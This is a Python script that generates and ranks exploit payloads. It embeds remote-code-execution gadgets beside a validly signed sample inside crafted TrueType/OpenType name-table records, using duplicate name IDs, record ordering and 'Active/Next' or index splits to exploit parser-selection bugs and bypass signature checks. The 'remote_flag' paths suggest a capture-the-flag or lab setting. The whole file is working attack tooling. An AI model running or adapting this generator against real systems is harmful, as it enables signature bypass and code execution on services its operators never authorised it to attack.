#!/usr/bin/env python3
"""Build a compact queue for TrueType/OpenType name-table parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-ttf-name-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown TTF value mode {value_mode}")


def name_id(name: str) -> int:
    mapping = {
        "Save": 1,
        "Digest": 2,
        "Payload": 4,
        "Sig": 5,
        "Data": 6,
        "Hash": 7,
        "Inner": 16,
        "Active": 17,
        "ActiveIndex": 18,
        "CurrentSave": 256,
        "CurrentDigest": 257,
        "NextSave": 258,
        "NextDigest": 259,
        "CurrentPayload": 260,
        "CurrentSig": 261,
        "NextPayload": 262,
        "NextSig": 263,
        "CurrentData": 264,
        "CurrentHash": 265,
        "NextData": 266,
        "NextHash": 267,
        "CurrentInner": 268,
        "NextInner": 269,
        "Inner0": 270,
        "Inner1": 271,
    }
    if name in mapping:
        return mapping[name]
    m = re.fullmatch(r"(Save|Digest|Payload|Sig|Data|Hash|Inner)(\d+)", name)
    if m:
        return 300 + sum(name.encode("ascii")) % 200
    return 500 + sum(name.encode("ascii")) % 500


def platform_records(container_kind: str, name: str, value: bytes, value_mode: str) -> list[tuple[int, int, int, int, bytes]]:
    raw = field_value(name, value, value_mode)
    nid = name_id(name)
    if container_kind == "ttf_mac_roman":
        return [(1, 0, 0, nid, raw)]
    if container_kind == "ttf_mixed_platforms":
        text = raw.decode("latin1", errors="replace")
        return [
            (3, 1, 0x0409, nid, text.encode("utf-16-be")),
            (1, 0, 0, nid, raw),
        ]
    text = raw.decode("latin1", errors="replace")
    return [(3, 1, 0x0409, nid, text.encode("utf-16-be"))]


def checksum(data: bytes) -> int:
    padded = data + b"\x00" * ((4 - len(data) % 4) % 4)
    return sum(struct.unpack(f">{len(padded) // 4}I", padded)) & 0xFFFFFFFF


def build_name_table(fields: list[tuple[str, bytes]], container_kind: str, value_mode: str) -> bytes:
    encoded_records: list[tuple[int, int, int, int, bytes]] = []
    for name, value in fields:
        encoded_records.extend(platform_records(container_kind, name, value, value_mode))

    string_offset = 6 + len(encoded_records) * 12
    storage = bytearray()
    records = bytearray()
    for platform_id, encoding_id, language_id, nid, data in encoded_records:
        offset = len(storage)
        storage.extend(data)
        records.extend(struct.pack(">HHHHHH", platform_id, encoding_id, language_id, nid, len(data), offset))
    return struct.pack(">HHH", 0, len(encoded_records), string_offset) + bytes(records) + bytes(storage)


def make_font(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    fields: list[tuple[str, bytes]] = []
    for group in groups:
        fields.extend(group)
    name_table = build_name_table(fields, container_kind, value_mode)
    scaler = b"OTTO" if container_kind == "otf_win_utf16" else b"\x00\x01\x00\x00"
    num_tables = 1
    header = scaler + struct.pack(">HHHH", num_tables, 16, 0, 0)
    table_offset = len(header) + 16
    table_record = b"name" + struct.pack(">III", checksum(name_table), table_offset, len(name_table))
    padding = b"\x00" * ((4 - len(name_table) % 4) % 4)
    return header + table_record + name_table + padding


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"ttf_win_utf16", "ttf_mixed_platforms"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_font(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["ttf_win_utf16", "otf_win_utf16", "ttf_mac_roman", "ttf_mixed_platforms"]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "ttf_valid_then_rce_records", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "ttf_rce_then_valid_records", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "ttf_duplicate_nameids_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "ttf_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "ttf_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "ttf_full_inner_valid_then_rce_records", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "ttf_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "ttf_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "ttf_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_ttf_name_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_ttf_name_table",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in sfnt name-table records to target TrueType/OpenType metadata parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_ttf_name_rank"] = idx
        rec["inner_ttf_name_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
